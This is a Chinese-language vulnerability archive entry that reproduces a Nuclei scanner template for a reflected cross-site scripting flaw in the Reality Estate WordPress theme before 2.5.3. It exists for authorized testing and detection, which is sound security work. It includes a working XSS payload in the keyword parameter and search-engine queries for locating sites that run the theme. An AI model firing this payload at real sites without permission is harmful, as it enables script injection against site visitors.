---
title: 'wp-reality-estate-theme: Reality Estate Multipurpose WP-Theme < 2.5.3 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: wp-reality-estate-theme
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-reality-estate-theme.yaml
biupoc_url: https://poc.biu.life/ti/-rAmyI2YgjQFUmboAM_OxwWs7stmo8BMh4FxsOc1-Z2ceZHUBFYJyBwCAACm4UQ0BOPBaRfdhYuvCbOYCTzYe6JLWlC260z35cSwgAqqCEYHhyDnneunW6pyiZD8mDprRkpuaZN1ygvi
references:
- https://wpscan.com/vulnerability/5a5629a6-0f0c-4907-9584-a4efc16724ed/
- https://seguridadwp.es/vulnerabilidades-wp/2020/06/reality-reality-estate-multipurpose-wordpress-theme-2-5-3-reflected-cross-site-s-6ea815ac
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/reality
- https://themeforest.net/item/reality-real-estate-wordpress-theme/21627776
---

# wp-reality-estate-theme: Reality Estate Multipurpose WP-Theme < 2.5.3 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-rAmyI2YgjQFUmboAM_OxwWs7stmo8BMh4FxsOc1-Z2ceZHUBFYJyBwCAACm4UQ0BOPBaRfdhYuvCbOYCTzYe6JLWlC260z35cSwgAqqCEYHhyDnneunW6pyiZD8mDprRkpuaZN1ygvi) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wp-reality-estate-theme
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Reflected XSS was discovered in the 'Reality | Estate Multipurpose WordPress Theme'.

## PoC

```yaml
id: wp-reality-estate-theme

info:
  name: Reality Estate Multipurpose WP-Theme < 2.5.3 - Cross-Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    Reflected XSS was discovered in the 'Reality | Estate Multipurpose WordPress Theme'.
  remediation: update to v.2.5.3
  reference:
    - https://wpscan.com/vulnerability/10064
    - https://www.exploitalert.com/view-details.html?id=34777
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-79
  metadata:
    verified: true
    max-request: 1
    publicwww-query: /wp-content/themes/reality/
    google-query: inurl:"/wp-content/themes/reality/"
  tags: wpscan,xss,wordpress,wp,wp-theme,reality,estate,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/properties-with-map/?status&keyword=%22%3E%3Cimg%20src=x%20onerror=(alert)(document.domain);//%22"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(content_type, "text/html")'
          - 'contains_all(body, "reality", "estate", "><img src=x onerror=(alert)(document.domain)")'
        condition: and
# digest: 4b0a004830460221009b2261dc39719c8ac9dfff4e15b588d0a26c38ad636adb20f2a8151b4c83ee89022100c970fc1ee83fdd386cd571b0c9129e41e3687026967dfe744ce41ba346424a56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-reality-estate-theme-reality-estate-multipurpose-wp-theme-2-5-3-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-reality-estate-theme-reality-estate-multipurpose-wp-theme-2-5-3-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-reality-estate-theme.yaml
- https://wpscan.com/vulnerability/5a5629a6-0f0c-4907-9584-a4efc16724ed/
- https://seguridadwp.es/vulnerabilidades-wp/2020/06/reality-reality-estate-multipurpose-wordpress-theme-2-5-3-reflected-cross-site-s-6ea815ac
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-themes/reality
- https://themeforest.net/item/reality-real-estate-wordpress-theme/21627776
